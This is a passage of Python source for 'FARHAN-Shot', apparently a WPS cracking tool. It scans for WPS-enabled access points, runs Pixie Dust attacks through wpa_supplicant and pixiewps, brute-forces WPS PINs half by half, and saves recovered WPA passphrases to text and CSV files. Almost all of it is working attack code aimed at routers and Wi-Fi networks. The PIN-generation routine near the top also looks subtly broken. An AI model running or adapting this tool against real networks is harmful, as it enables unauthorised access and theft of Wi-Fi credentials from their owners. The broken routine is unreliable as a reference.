        nic = [
            (mac_int & 0xFFFF) >> 12,
            (mac_int & 0xFFF) >> 8,
            (mac_int & 0xFF) >> 4,
            mac_int & 0xF,
        ]
        
        bk1 = init.get('bk1', 60)
        bk2 = init.get('bk2', 195)
        k1 = init.get('k1', 0) & 0xF
        k2 = init.get('k2', 0) & 0xF
        pin = init.get('pin', 0)
        xor_val = init.get('xor', 0)
        sub = init.get('sub', 0)
        
        sk = init.get('sk', 0)
        skv = init.get('skv', 0)
        bx = init.get('bx', [])
        
        # Compute mixing keys
        for i in range(4):
            if bk1c := bk1:
                k1 += nic[i] if i < 4 else sn_nibbles[i - 4]
                bk1c >>= 1
        
        for i in range(4):
            if bk2c := bk2:
                k2 += nic[i] if i < 4 else sn_nibbles[i - 4]
                bk2c >>= 1
        
        k1 &= 0xF
        k2 &= 0xF
        
        # PIN calculation
        for i in range(8):
            if sub & 1:
                pin += nic[i % 4] ^ sn_nibbles[i % 4]
            else:
                pin += nic[i % 4] + sn_nibbles[i % 4]
            pin &= 0xFFFFFFFF
        
        pin ^= xor_val
        pin = (pin << k1) | (pin >> (32 - k1))
        pin = (pin + sk) & 0xFFFFFFFF
        pin ^= (1 << k2)
        
        pin = (pin + bk1) & 0xFFFFFFFF
        pin = (pin << 3) & 0xFFFFFFFF
        pin = (pin + bk2) & 0xFFFFFFFF
        
        pin %= 10000000
        return pin


# 
# NETWORK ADDRESS CLASS
# 

class NetworkAddress:
    """MAC address representation with conversion utilities."""
    
    def __init__(self, mac):
        if isinstance(mac, int):
            self._int_repr = mac
            self._str_repr = self._int2mac(mac)
        elif isinstance(mac, str):
            self._str_repr = mac.replace('-', ':').replace('.', ':').upper()
            self._int_repr = self._mac2int(mac)
        else:
            raise ValueError(f'{err} MAC address must be string or integer')
    
    @property
    def string(self):
        return self._str_repr
    
    @string.setter
    def string(self, value):
        self._str_repr = value
        self._int_repr = self._mac2int(value)
    
    @property
    def integer(self):
        return self._int_repr
    
    @integer.setter
    def integer(self, value):
        self._int_repr = value
        self._str_repr = self._int2mac(value)
    
    def __int__(self):
        return self.integer
    
    def __str__(self):
        return self.string
    
    def __iadd__(self, other):
        self.integer += other
        return self
    
    def __isub__(self, other):
        self.integer -= other
        return self
    
    def __eq__(self, other):
        return self.integer == other.integer
    
    def __ne__(self, other):
        return self.integer != other.integer
    
    def __lt__(self, other):
        return self.integer < other.integer
    
    def __gt__(self, other):
        return self.integer > other.integer
    
    @staticmethod
    def _mac2int(mac):
        return int(mac.replace(':', ''), 16)
    
    @staticmethod
    def _int2mac(mac):
        mac = hex(mac).split('x')[-1].upper()
        mac = mac.zfill(12)
        mac = ':'.join(mac[i:i+2] for i in range(0, 12, 2))
        return mac
    
    def __repr__(self):
        return f'NetworkAddress(string={self._str_repr}, integer={self._int_repr})'


# 
# ANDROID NETWORK HELPER
# 

def isAndroid():
    """Check if running on Android."""
    return bool(hasattr(sys, 'getandroidapilevel'))


class AndroidNetwork:
    """Handle Android Wi-Fi state management."""
    
    def __init__(self):
        self.ENABLED_SCANNING = 0
    
    def storeAlwaysScanState(self):
        """Store current Wi-Fi scan state."""
        settings_cmd = ['settings', 'get', 'global', 'wifi_scan_always_enabled']
        try:
            result = subprocess.run(settings_cmd, encoding='utf-8', stdout=subprocess.PIPE, stderr=subprocess.PIPE, check=True)
            if result.stdout.strip() == '1':
                self.ENABLED_SCANNING = 1
        except subprocess.CalledProcessError as e:
            print(f"{err} Error retrieving scan state: {e}")
    
    def disableWifi(self, force_disable: bool = False, whisper: bool = False):
        """Disable Wi-Fi on Android."""
        if not whisper:
            print(f'{info} Android: disabling Wi-Fi')
        
        wifi_disable_cmd = ['cmd', 'wifi', 'set-wifi-enabled', 'disabled']
        wifi_scan_cmd = ['cmd', '-w', 'wifi', 'set-scan-always-available', 'disabled']
        
        try:
            subprocess.run(wifi_disable_cmd, check=True)
            if self.ENABLED_SCANNING == 1 or force_disable:
                subprocess.run(wifi_scan_cmd, check=True)
            time.sleep(3)
        except subprocess.CalledProcessError as e:
            print(f"{err} Error disabling Wi-Fi: {e}")
    
    def enableWifi(self, force_enable: bool = False, whisper: bool = False):
        """Enable Wi-Fi on Android."""
        if not whisper:
            print(f'{info} Android: Enabling Wi-Fi')
        
        wifi_enable_cmd = ['cmd', 'wifi', 'set-wifi-enabled', 'enabled']
        wifi_scan_cmd = ['cmd', '-w', 'wifi', 'set-scan-always-available', 'enabled']
        
        try:
            subprocess.run(wifi_enable_cmd, check=True)
            if self.ENABLED_SCANNING == 1 or force_enable:
                subprocess.run(wifi_scan_cmd, check=True)
        except subprocess.CalledProcessError as e:
            print(f"{err} Error enabling Wi-Fi: {e}")


# 
# UTILITY FUNCTIONS
# 

def get_hex(line: str) -> str:
    """Extract hex data from wpa_supplicant output line."""
    if 'hexdump' in line:
        parts = line.split('hexdump')[1].strip(' :').split()
        return ''.join(parts)
    return ''


def save_entry(ssid: str, pin: str, psk: str, file_path: str = "store/FARHAN-Shot_crack_data.txt"):
    """Save cracked credentials to file."""
    try:
        if not os.path.exists(file_path):
            os.makedirs(os.path.dirname(file_path), exist_ok=True)
            open(file_path, 'w').close()
        
        now = datetime.now()
        timestamp = now.strftime("%Y-%m-%d %I:%M:%S %p")
        
        entry = (
            f"TOOL: FARHAN-Shot by @Gtajisan\n"
            f"SSID: {ssid}\n"
            f"PIN: {pin}\n"
            f"Pass: {psk}\n"
            f"TIME: {timestamp}\n"
            "----------------------------------------\n"
        )
        
        with open(file_path, "a") as file:
            file.write(entry)
        
        print(f"{ok} Data saved successfully at: {file_path}")
    except Exception as e:
        print(f"{err} Error saving data: {e}")


# 
# WIFI SCANNER CLASS
# 

class WiFiScanner:
    """Wi-Fi network scanner with WPS detection."""
    
    def __init__(self, interface: str, vuln_list: Optional[List[str]] = None):
        self.interface = interface
        self.vuln_list = vuln_list or []
        self.stored = self._load_stored_networks()
    
    def _load_stored_networks(self) -> List[Tuple[str, str]]:
        """Load previously cracked networks."""
        try:
            reports_fname = os.path.dirname(os.path.realpath(__file__)) + '/reports/stored.csv'
            with open(reports_fname, 'r', newline='', encoding='utf-8', errors='replace') as file:
                csvReader = csv.reader(file, delimiter=';', quoting=csv.QUOTE_ALL)
                next(csvReader)  # Skip header
                return [(row[1], row[2]) for row in csvReader if len(row) >= 3]
        except FileNotFoundError:
            return []
    
    def iw_scanner(self) -> Dict[int, dict]:
        """Parse iw scan results and return networks."""
        def handle_network(line, result, networks):
            networks.append({
                'Security type': 'Unknown',
                'WPS': False,
                'WPS locked': False,
                'WPS state': WPSState.UNKNOWN,
                'Model': '',
                'Model number': '',
                'Device name': '',
                'ESSID': ''
            })
            networks[-1]['BSSID'] = result.group(1).upper()
        
        def handle_essid(line, result, networks):
            try:
                d = result.group(1)
                networks[-1]['ESSID'] = codecs.decode(d, 'unicode-escape').encode('latin1').decode('utf-8', errors='replace')
            except Exception:
                networks[-1]['ESSID'] = ''
        
        def handle_level(line, result, networks):
            networks[-1]['Level'] = int(float(result.group(1)))
        
        def handle_securityType(line, result, networks):
            sec = networks[-1]['Security type']
            if result.group(1) == 'capability':
                sec = 'WEP' if 'Privacy' in result.group(2) else 'Open'
            elif sec == 'WEP':
                if result.group(1) == 'RSN':
                    sec = 'WPA2'
                elif result.group(1) == 'WPA':
                    sec = 'WPA'
            elif sec == 'WPA':
                if result.group(1) == 'RSN':
                    sec = 'WPA/WPA2'
            elif sec == 'WPA2':
                if result.group(1) == 'WPA':
                    sec = 'WPA/WPA2'
            networks[-1]['Security type'] = sec
        
        def handle_wps(line, result, networks):
            networks[-1]['WPS'] = result.group(1)
            networks[-1]['WPS state'] = WPSState.WPS_ENABLED
        
        def handle_wpsLocked(line, result, networks):
            flag = int(result.group(1), 16)
            if flag:
                networks[-1]['WPS locked'] = True
                networks[-1]['WPS state'] = WPSState.WPS_LOCKED_PERMANENT
        
        def handle_model(line, result, networks):
            try:
                d = result.group(1)
                networks[-1]['Model'] = codecs.decode(d, 'unicode-escape').encode('latin1').decode('utf-8', errors='replace')
            except Exception:
                pass
        
        def handle_modelNumber(line, result, networks):
            try:
                d = result.group(1)
                networks[-1]['Model number'] = codecs.decode(d, 'unicode-escape').encode('latin1').decode('utf-8', errors='replace')
            except Exception:
                pass
        
        def handle_deviceName(line, result, networks):
            try:
                d = result.group(1)
                networks[-1]['Device name'] = codecs.decode(d, 'unicode-escape').encode('latin1').decode('utf-8', errors='replace')
            except Exception:
                pass
        
        cmd = f'iw dev {self.interface} scan'
        proc = subprocess.run(cmd, shell=True, stdout=subprocess.PIPE, stderr=subprocess.STDOUT, encoding='utf-8', errors='replace')
        lines = proc.stdout.splitlines()
        networks = []
        
        matchers = {
            re.compile(r'BSS (\S+)( )?\(on \w+\)'): handle_network,
            re.compile(r'SSID: (.*)'): handle_essid,
            re.compile(r'signal: ([+-]?([0-9]*[.])?[0-9]+) dBm'): handle_level,
            re.compile(r'(capability): (.+)'): handle_securityType,
            re.compile(r'(RSN):\t [*] Version: (\d+)'): handle_securityType,
            re.compile(r'(WPA):\t [*] Version: (\d+)'): handle_securityType,
            re.compile(r'WPS:\t [*] Version: (([0-9]*[.])?[0-9]+)'): handle_wps,
            re.compile(r' [*] AP setup locked: (0x[0-9]+)'): handle_wpsLocked,
            re.compile(r' [*] Model: (.*)'): handle_model,
            re.compile(r' [*] Model Number: (.*)'): handle_modelNumber,
            re.compile(r' [*] Device name: (.*)'): handle_deviceName
        }
        
        for line in lines:
            if line.startswith('command failed:'):
                print(f'{err} Error: {line}')
                return {}
            line = line.strip('\t')
            for regexp, handler in matchers.items():
                res = re.match(regexp, line)
                if res:
                    handler(line, res, networks)
        
        # Filter WPS networks
        networks = [n for n in networks if n.get('WPS', False)]
        if not networks:
            return {}
        
        # Sort by signal level
        networks.sort(key=lambda x: x.get('Level', -100), reverse=True)
        
        # Create numbered dictionary
        return {(i + 1): network for i, network in enumerate(networks)}
    
    def prompt_network(self) -> Optional[Tuple[str, str]]:
        """Prompt user to select a network."""
        os.system('clear')
        print(_load_banner())
        
        networks = self.iw_scanner()
        if not networks:
            print(f'{err} No WPS networks found.')
            return None
        
        # Print legend
        if self.vuln_list:
            print('Legend: {G}Possibly vulnerable{R} | {R}WPS locked{R} | {Y}Already stored{R}'.format(
                G=green, R=reset, Y=yellow))
        print('\nNetworks list:')
        print('{:<4} {:<18} {:<25} {:<8} {:<4} {:<20} {:<}'.format(
            '#', 'BSSID', 'ESSID', 'Sec.', 'PWR', 'WPS State', 'Device'))
        
        network_list_items = list(networks.items())
        if getattr(args, 'reverse_scan', False):
            network_list_items = network_list_items[::-1]
        
        for n, network in network_list_items:
            model = '{} {}'.format(network['Model'], network['Model number']).strip()
            essid = network['ESSID'][:25]
            device = network['Device name'][:20] if network['Device name'] else ''
            wps_state = network['WPS state'].name.replace('WPS_', '')
            
            line = '{:<4} {:<18} {:<25} {:<8} {:<4} {:<20} {:<}'.format(
                f'{n}|', network['BSSID'], essid, network['Security type'],
                network['Level'], wps_state, device)
            
            if (network['BSSID'], network['ESSID']) in self.stored:
                print(f'{yellow}{line}{reset}')
            elif network['WPS locked']:
                print(f'{red}{line}{reset}')
            elif self.vuln_list and model in self.vuln_list:
                print(f'{green}{line}{reset}')
            else:
                print(line)
        
        # Network selection loop
        while True:
            try:
                networkNo = input(f'\n{ask} Select target (press Enter to refresh): ')
                if networkNo.lower() in ('r', '0', ''):
                    return self.prompt_network()
                elif int(networkNo) in networks.keys():
                    net = networks[int(networkNo)]
                    return net['BSSID'], net.get('ESSID', '')
                else:
                    raise IndexError
            except (ValueError, IndexError):
                print(f'{err} Invalid selection')


# 
# MAIN COMPANION CLASS
# 

class Companion:
    """Main application class for WPS attacks."""
    
    def __init__(self, interface: str, save_result: bool = False, print_debug: bool = False):
        self.interface = interface
        self.save_result = save_result
        self.print_debug = print_debug
        
        # Initialize temporary files and directories
        self.tempdir = tempfile.mkdtemp()
        with tempfile.NamedTemporaryFile(mode='w', suffix='.conf', delete=False) as temp:
            temp.write('ctrl_interface={}\nctrl_interface_group=root\nupdate_config=1\n'.format(self.tempdir))
            self.tempconf = temp.name
        self.wpas_ctrl_path = f"{self.tempdir}/{interface}"
        
        # Initialize wpa_supplicant
        self.__init_wpa_supplicant()
        
        # Initialize socket
        self.res_socket_file = f"{tempfile._get_default_tempdir()}/{next(tempfile._get_candidate_names())}"
        self.retsock = socket.socket(socket.AF_UNIX, socket.SOCK_DGRAM)
        self.retsock.bind(self.res_socket_file)
        
        # Initialize data structures
        self.pixie_creds = PixiewpsData()
        self.connection_status = ConnectionStatus()
        self.bruteforce = BruteforceStatus()
        
        # Setup directories
        user_home = str(pathlib.Path.home())
        self.sessions_dir = f'{user_home}/.FARHAN-Shot/sessions/'
        self.pixiewps_dir = f'{user_home}/.FARHAN-Shot/pixiewps/'
        self.reports_dir = os.path.dirname(os.path.realpath(__file__)) + '/reports/'
        
        for directory in [self.sessions_dir, self.pixiewps_dir]:
            if not os.path.exists(directory):
                os.makedirs(directory)
        
        # Initialize PIN generator
        self.generator = WPSpin()
        
        # Register cleanup
        atexit.register(self.cleanup)
    
    def __init_wpa_supplicant(self):
        """Initialize wpa_supplicant."""
        print(f'{info} Running wpa_supplicant...')
        cmd = f'wpa_supplicant -K -d -Dnl80211,wext,hostapd,wired -i{self.interface} -c{self.tempconf}'
        self.wpas = subprocess.Popen(cmd, shell=True, stdout=subprocess.PIPE,
                                     stderr=subprocess.STDOUT, encoding='utf-8', errors='replace')
        
        # Wait for control interface
        timeout = 30
        start = time.time()
        while True:
            ret = self.wpas.poll()
            if ret is not None and ret != 0:
                error_output = self.wpas.communicate()[0]
                raise ValueError(f'{err} wpa_supplicant error: {error_output}')
            if os.path.exists(self.wpas_ctrl_path):
                break
            if time.time() - start > timeout:
                raise TimeoutError(f'{err} wpa_supplicant timeout')
            time.sleep(0.1)
    
    def sendOnly(self, command: str):
        """Send command to wpa_supplicant without response."""
        self.retsock.sendto(command.encode(), self.wpas_ctrl_path)
    
    def sendAndReceive(self, command: str) -> str:
        """Send command and receive response."""
        self.retsock.sendto(command.encode(), self.wpas_ctrl_path)
        b, _ = self.retsock.recvfrom(4096)
        return b.decode('utf-8', errors='replace')
    
    def _explain_wpas_status(self, command: str, respond: str) -> str:
        """Explain wpa_supplicant error status."""
        if command.startswith(('WPS_REG', 'WPS_PBC')):
            if respond == 'UNKNOWN COMMAND':
                return (f'{err} wpa_supplicant compiled without WPS support. '
                        'Rebuild with CONFIG_WPS=y')
        return f'{err} Unexpected response: {respond}'
    
    def __handle_wpas(self, pixiemode: bool = False, pbc_mode: bool = False, verbose: Optional[bool] = None) -> bool:
        """Handle wpa_supplicant output."""
        if verbose is None:
            verbose = self.print_debug
        
        line = self.wpas.stdout.readline()
        if not line:
            self.wpas.wait()
            return False
        
        line = line.rstrip('\n')
        
        if verbose:
            sys.stderr.write(line + '\n')
        
        # Track response time
        self.connection_status.update_response_time()
        
        # WPS message handling
        if line.startswith('WPS: '):
            if 'Building Message M' in line:
                n = int(line.split('Building Message M')[1].replace('D', ''))
                self.connection_status.last_m_message = n
                self.connection_status.phase = 'wps_exchange'
                print(f'{info} Sending WPS Message M{n}...')
            elif 'Received M' in line:
                n = int(line.split('Received M')[1])
                self.connection_status.last_m_message = n
                print(f'{info} Received WPS Message M{n}')
                if n == 5:
                    print(f'{ok} First half of PIN validated')
                    self.connection_status.wps_state = WPSState.WPS_ENABLED
            elif 'Received WSC_NACK' in line:
                self.connection_status.status = 'WSC_NACK'
                if pixiemode:
                    print(f'{info} WSC NACK received (Pixie Dust: crypto data captured)')
                else:
                    print(f'{err} Wrong PIN code')
            elif 'Enrollee Nonce' in line and 'hexdump' in line:
                self.pixie_creds.e_nonce = get_hex(line)
                if len(self.pixie_creds.e_nonce) == 32 and pixiemode:
                    print(f'{p_status} E-Nonce: {self.pixie_creds.e_nonce[:16]}...')
            elif 'DH own Public Key' in line and 'hexdump' in line:
                self.pixie_creds.pkr = get_hex(line)
                if len(self.pixie_creds.pkr) == 384 and pixiemode:
                    print(f'{p_status} PKR: {self.pixie_creds.pkr[:16]}...')
            elif 'DH peer Public Key' in line and 'hexdump' in line:
                self.pixie_creds.pke = get_hex(line)
                if len(self.pixie_creds.pke) == 384 and pixiemode:
                    print(f'{p_status} PKE: {self.pixie_creds.pke[:16]}...')
            elif 'AuthKey' in line and 'hexdump' in line:
                self.pixie_creds.authkey = get_hex(line)
                if len(self.pixie_creds.authkey) == 64 and pixiemode:
                    print(f'{p_status} AuthKey: {self.pixie_creds.authkey[:16]}...')
            elif 'E-Hash1' in line and 'hexdump' in line:
                self.pixie_creds.e_hash1 = get_hex(line)
                if len(self.pixie_creds.e_hash1) == 64 and pixiemode:
                    print(f'{p_status} E-Hash1: {self.pixie_creds.e_hash1[:16]}...')
                    # Check for Pixie Dust vulnerability
                    self.connection_status.wps_state = WPSState.WPS_PIXIE_VULNERABLE
            elif 'E-Hash2' in line and 'hexdump' in line:
                self.pixie_creds.e_hash2 = get_hex(line)
                if len(self.pixie_creds.e_hash2) == 64 and pixiemode:
                    print(f'{p_status} E-Hash2: {self.pixie_creds.e_hash2[:16]}...')
            elif 'Network Key' in line and 'hexdump' in line:
                self.connection_status.status = 'GOT_PSK'
                self.connection_status.wpa_psk = bytes.fromhex(get_hex(line)).decode('utf-8', errors='replace')
        
        # State handling
        elif ': State: ' in line:
            if '-> SCANNING' in line:
                self.connection_status.status = 'scanning'
                self.connection_status.phase = 'scanning'
                print(f'{info} Scanning...')
            elif 'COMPLETED' in line:
                print(f'{ok} Connection completed')
        
        # WPS failure handling
        elif 'WPS-FAIL' in line and self.connection_status.status:
            # Don't abort pixiemode before M4
            if not pixiemode or self.connection_status.last_m_message >= 4:
                self.connection_status.status = 'WPS_FAIL'
                
                # Detect lock state
                if 'locked' in line.lower():
                    if 'temporarily' in line.lower():
                        self.connection_status.wps_state = WPSState.WPS_LOCKED_TEMPORARY
                        print(f'{warn} WPS temporarily locked (rate-limiting detected)')
                    else:
                        self.connection_status.wps_state = WPSState.WPS_LOCKED_PERMANENT
                        print(f'{err} WPS permanently locked')
                else:
                    print(f'{err} WPS transaction failed')
        
        # Authentication handling
        elif 'Trying to authenticate with' in line:
            self.connection_status.status = 'authenticating'
            self.connection_status.phase = 'authenticating'
            if 'SSID' in line:
                try:
                    self.connection_status.essid = codecs.decode("'".join(line.split("'")[1:-1]), 'unicode-escape').encode('latin1').decode('utf-8', errors='replace')
                except Exception:
                    self.connection_status.essid = ''
            print(f'{info} Authenticating...')
        elif 'Authentication response' in line:
            print(f'{ok} Authenticated')
        elif 'Trying to associate with' in line:
            self.connection_status.status = 'associating'
            self.connection_status.phase = 'associating'
            if 'SSID' in line:
                try:
                    self.connection_status.essid = codecs.decode("'".join(line.split("'")[1:-1]), 'unicode-escape').encode('latin1').decode('utf-8', errors='replace')
                except Exception:
                    self.connection_status.essid = ''
            print(f'{info} Associating with AP...')
        elif 'Associated with' in line and self.interface in line:
            bssid = line.split()[-1].upper()
            if self.connection_status.essid:
                print(f'{ok} Associated with {bssid} (ESSID: {self.connection_status.essid})')
            else:
                print(f'{ok} Associated with {bssid}')
        
        # EAPOL handling
        elif 'EAPOL: txStart' in line:
            self.connection_status.status = 'eapol_start'
            self.connection_status.phase = 'wps_exchange'
            print(f'{info} Sending EAPOL Start...')
        elif 'EAP entering state IDENTITY' in line:
            print(f'{info} Received Identity Request')
        elif 'using real identity' in line:
            print(f'{info} Sending Identity Response...')
        
        # PBC mode handling
        elif pbc_mode and 'selected BSS ' in line:
            bssid = line.split('selected BSS ')[-1].split()[0].upper()
            self.connection_status.bssid = bssid
            self.connection_status.wps_state = WPSState.WPS_PBC_MODE
            print(f'{info} Selected AP for PBC: {bssid}')
        
        return True
    
    def __runPixiewps(self, showcmd: bool = False, full_range: bool = False) -> Optional[str]:
        """Run Pixiewps to crack WPS PIN."""
        print(f"{info} Running Pixiewps...")
        
        if not self.pixie_creds.got_all():
            missing = self.pixie_creds.get_missing_fields()
            print(f"{warn} Missing data for Pixie Dust: {', '.join(missing)}")
            print(f"{info} Try moving closer to the AP for better signal")
            return None
        
        cmd = self.pixie_creds.get_pixie_cmd(full_range)
        if showcmd:
            print(f"{info} Command: {cmd}")
        
        r = subprocess.run(cmd, shell=True, stdout=subprocess.PIPE, stderr=sys.stdout, encoding='utf-8', errors='replace')
        print(r.stdout)
        
        if r.returncode == 0:
            lines = r.stdout.splitlines()
            for line in lines:
                if '[+]' in line and 'WPS pin' in line:
                    pin = line.split(':')[-1].strip()
                    if pin == '<empty>':
                        pin = "''"
                    return pin
        
        # Check for "might be vulnerable" status
        stdout_lower = r.stdout.lower()
        might_vulnerable = 'might' in stdout_lower and 'vulnerable' in stdout_lower
        
        if might_vulnerable and not full_range:
            print(f'{warn} AP might be vulnerable - retrying with --force...')
            return self.__runPixiewps(showcmd, full_range=True)
        
        # Provide user guidance
        print(f'{warn} Pixiewps could not recover PIN')
        print(f'{info} Possible reasons:')
        print(f'  - AP uses strong RNG (not vulnerable to Pixie Dust)')
        print(f'  - Nonces have changed (run -K again)')
        print(f'  - Weak signal causing data corruption')
        print(f'{info} Try: Move closer to AP, then re-run with -K')
        
        return None
    
    def __credentialPrint(self, wps_pin: str = None, wpa_psk: str = None, essid: str = None):
        """Print recovered credentials."""
        print(f"\n{green}{'='*50}{reset}")
        print(f"{ok} {cyan}WPS PIN:{reset} {white}{wps_pin}{reset}")
        print(f"{ok} {cyan}WPA PSK:{reset} {white}{wpa_psk}{reset}")
        print(f"{ok} {cyan}AP SSID:{reset} {white}{essid}{reset}")
        print(f"{green}{'='*50}{reset}\n")
        
        save_entry(ssid=essid, pin=wps_pin, psk=wpa_psk)
    
    def __saveResult(self, bssid: str, essid: str, wps_pin: str, wpa_psk: str):
        """Save credentials to reports directory."""
        if not os.path.exists(self.reports_dir):
            os.makedirs(self.reports_dir)
        
        filename = self.reports_dir + 'stored'
        dateStr = datetime.now().strftime("%d.%m.%Y %H:%M")
        
        # Save to text file
        with open(filename + '.txt', 'a', encoding='utf-8') as file:
            file.write(f'{dateStr}\nBSSID: {bssid}\nESSID: {essid}\nWPS PIN: {wps_pin}\nWPA PSK: {wpa_psk}\n\n')
        
        # Save to CSV
        writeHeader = not os.path.isfile(filename + '.csv')
        with open(filename + '.csv', 'a', newline='', encoding='utf-8') as file:
            csvWriter = csv.writer(file, delimiter=';', quoting=csv.QUOTE_ALL)
            if writeHeader:
                csvWriter.writerow(['Date', 'BSSID', 'ESSID', 'WPS PIN', 'WPA PSK'])
            csvWriter.writerow([dateStr, bssid, essid, wps_pin, wpa_psk])
        
        print(f'{info} Credentials saved to {filename}.txt and {filename}.csv')
    
    def __savePin(self, bssid: str, pin: str):
        """Save calculated PIN for later use."""
        filename = self.pixiewps_dir + f'{bssid.replace(":", "").upper()}.run'
        with open(filename, 'w') as file:
            file.write(pin)
        print(f'{info} PIN saved in {filename}')
    
    def __prompt_wpspin(self, bssid: str) -> Optional[str]:
        """Prompt user to select from generated PINs."""
        pins = self.generator.getSuggested(bssid)
        
        if len(pins) > 1:
            print(f'{info} PINs generated for {bssid}:')
            print('{:<3} {:<10} {:<}'.format('#', 'PIN', 'Algorithm'))
            for i, pin in enumerate(pins, 1):
                print(f'{i:<3} {pin["pin"]:<10} {pin["name"]}')
            
            while True:
                pinNo = input(f'{ask} Select the PIN: ')
                try:
                    if 1 <= int(pinNo) <= len(pins):
                        return pins[int(pinNo) - 1]['pin']
                    raise ValueError
                except (ValueError, IndexError):
                    print(f'{err} Invalid selection')
        elif len(pins) == 1:
            print(f'{info} Using generated PIN: {pins[0]["name"]}')
            return pins[0]['pin']
        
        return None
    
    def __wps_connection(self, bssid: str = None, pin: str = None, pixiemode: bool = False,
                         pbc_mode: bool = False, verbose: Optional[bool] = None) -> bool:
        """Perform WPS connection."""
        if verbose is None:
            verbose = self.print_debug
        
        self.pixie_creds.clear()
        self.connection_status.clear()
        
        # Clean pipe
        self.wpas.stdout.read(300)
        
        # Build command
        if pbc_mode:
            cmd = f'WPS_PBC {bssid}' if bssid else 'WPS_PBC'
            print(f"{info} Starting WPS push button connection...")
        else:
            print(f"{info} Trying PIN '{pin}'...")
            cmd = f'WPS_REG {bssid} {pin}'
        
        r = self.sendAndReceive(cmd)
        if 'OK' not in r:
            self.connection_status.status = 'WPS_FAIL'
            print(self._explain_wpas_status(cmd, r))
            return False
        
        # Main WPS exchange loop
        while True:
            res = self.__handle_wpas(pixiemode=pixiemode, pbc_mode=pbc_mode, verbose=verbose)
            if not res:
                break
            if self.connection_status.status in ('WSC_NACK', 'GOT_PSK', 'WPS_FAIL'):
                break
        
        self.sendOnly('WPS_CANCEL')
        return self.connection_status.status == 'GOT_PSK'
    
    def single_connection(self, bssid: str = None, ssid: str = None, pin: str = None,
                          pixiemode: bool = False, pbc_mode: bool = False,
                          showpixiecmd: bool = False, pixieforce: bool = False,
                          store_pin_on_fail: bool = False) -> bool:
        """Execute single WPS connection attempt."""
        
        # Get PIN if not provided
        if not pin:
            if pixiemode:
                # Try saved PIN first
                try:
                    filename = self.pixiewps_dir + f'{bssid.replace(":", "").upper()}.run'
                    with open(filename, 'r') as file:
                        saved_pin = file.readline().strip()
                        if input(f'{ask} Use saved PIN {saved_pin}? [Y/n]: ').lower() != 'n':
                            pin = saved_pin
                        else:
                            raise FileNotFoundError
                except (FileNotFoundError, IOError):
                    pin = self.generator.getLikely(bssid) or '12345670'
            elif not pbc_mode:
                pin = self.__prompt_wpspin(bssid) or '12345670'
        
        # PBC mode
        if pbc_mode:
            self.__wps_connection(bssid, pbc_mode=True)
            bssid = self.connection_status.bssid
            pin = '<PBC mode>'
        elif store_pin_on_fail:
            try:
                self.__wps_connection(bssid, pin, pixiemode)
            except KeyboardInterrupt:
                print("\nAborting...")
                self.__savePin(bssid, pin)
                return False
        else:
            self.__wps_connection(bssid, pin, pixiemode)
        
        # Check for success
        if self.connection_status.status == 'GOT_PSK':
            self.__credentialPrint(pin, self.connection_status.wpa_psk, self.connection_status.essid)
            if self.save_result:
                self.__saveResult(bssid, self.connection_status.essid, pin, self.connection_status.wpa_psk)
            
            # Clean up saved PIN
            if not pbc_mode:
                try:
                    filename = self.pixiewps_dir + f'{bssid.replace(":", "").upper()}.run'
                    os.remove(filename)
                except FileNotFoundError:
                    pass
            
            return True
        
        # Pixie Dust mode
        if pixiemode:
            if self.pixie_creds.got_all():
                pixiedust_pin = self.__runPixiewps(showpixiecmd, pixieforce)
                if pixiedust_pin:
                    # Retry with recovered PIN
                    return self.single_connection(bssid, pin=pixiedust_pin, pixiemode=False,
                                                  store_pin_on_fail=True)
                
                # Provide diagnostic information
                print(f'{err} Pixie Dust attack failed')
                print(f'{info} WPS State: {self.connection_status.get_wps_state_description()}')
                print(f'{info} Last M-Message: M{self.connection_status.last_m_message}')
                
                missing = self.pixie_creds.get_missing_fields()
                if missing:
                    print(f'{warn} Missing cryptographic data: {", ".join(missing)}')
                
                if self.connection_status.last_m_message < 4:
                    print(f'{warn} Handshake stopped early. AP may be rate-limiting or patched.')
                    print(f'{info} Try: Move closer to AP, wait a few minutes, then retry')
                else:
                    print(f'{info} All data captured but PIN not cracked.')
                    print(f'{info} AP may use strong RNG. Try with -F for full range attack.')
            else:
                # Data incomplete
                missing = self.pixie_creds.get_missing_fields()
                print(f'{err} Pixie Dust data incomplete')
                print(f'{warn} Missing: {", ".join(missing)}')
                print(f'{info} Last M-Message received: M{self.connection_status.last_m_message}')
                
                if self.connection_status.last_m_message < 4:
                    print(f'{warn} AP did not send E-Hash values (stopped at M{self.connection_status.last_m_message})')
                    print(f'{info} This usually means:')
                    print(f'  - WPS is rate-limited or locked')
                    print(f'  - Signal is too weak')
                    print(f'  - AP has protection against Pixie Dust')
                
                print(f'{info} Run with -v to see raw wpa_supplicant output')
            
            return False
        
        # Failed with provided PIN
        if store_pin_on_fail:
            self.__savePin(bssid, pin)
        
        return False
    
    def smart_bruteforce(self, bssid: str, start_pin: str = None, delay: float = None):
        """Smart half-PIN bruteforce attack."""
        # Determine starting mask
        if not start_pin or len(start_pin) < 4:
            # Try to restore session
            try:
                filename = self.sessions_dir + f'{bssid.replace(":", "").upper()}.run'
                if os.path.exists(filename):
                    with open(filename, 'r') as file:
                        if input(f'{ask} Restore previous session? [Y/n]: ').lower() != 'n':
                            mask = file.readline().strip()
                        else:
                            raise FileNotFoundError
                else:
                    raise FileNotFoundError
            except FileNotFoundError:
                mask = '0000'
        else:
            mask = start_pin[:7]
        
        try:
            self.bruteforce.clear()
            self.bruteforce.mask = mask
            
            if len(mask) == 4:
                # First half bruteforce
                f_half = self.__first_half_bruteforce(bssid, mask, delay)
                if f_half and self.connection_status.status != 'GOT_PSK':
                    self.__second_half_bruteforce(bssid, f_half, '001', delay)
            elif len(mask) == 7:
                # Second half only
                f_half = mask[:4]
                s_half = mask[4:]
                self.__second_half_bruteforce(bssid, f_half, s_half, delay)
            
            raise KeyboardInterrupt
        
        except KeyboardInterrupt:
            print("\nAborting...")
            filename = self.sessions_dir + f'{bssid.replace(":", "").upper()}.run'
            with open(filename, 'w') as file:
                file.write(self.bruteforce.mask)
            print(f'{info} Session saved in {filename}')
            if getattr(args, 'loop', False):
                raise KeyboardInterrupt
    
    def __first_half_bruteforce(self, bssid: str, f_half: str, delay: float = None) -> Optional[str]:
        """Bruteforce first 4 digits of WPS PIN."""
        checksum = self.generator.checksum
        
        while int(f_half) < 10000:
            t = int(f_half + '000')
            pin = f'{f_half}000{checksum(t)}'
            self.single_connection(bssid, pin)
            
            if self.connection_status.isFirstHalfValid():
                print(f'{ok} First half found: {f_half}')
                return f_half
            elif self.connection_status.status == 'WPS_FAIL':
